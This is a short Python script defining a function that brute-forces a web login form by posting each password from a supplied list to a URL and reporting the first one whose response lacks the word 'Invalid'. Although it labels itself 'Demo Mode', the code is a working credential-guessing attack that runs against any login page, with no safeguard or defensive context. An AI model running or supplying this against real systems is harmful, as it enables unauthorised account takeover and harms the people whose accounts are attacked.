import requests

def login_bruteforce(url, username, password_list):
    print("\n[+] Starting Brute Force (Demo Mode)\n")

    for password in password_list:
        data = {
            "username": username,
            "password": password
        }

        response = requests.post(url, data=data)

        if "Invalid" not in response.text:
            print(f"[SUCCESS] Password Found: {password}")
            return
        else:
            print(f"[FAILED] {password}")

    print("\n[-] Password Not Found")
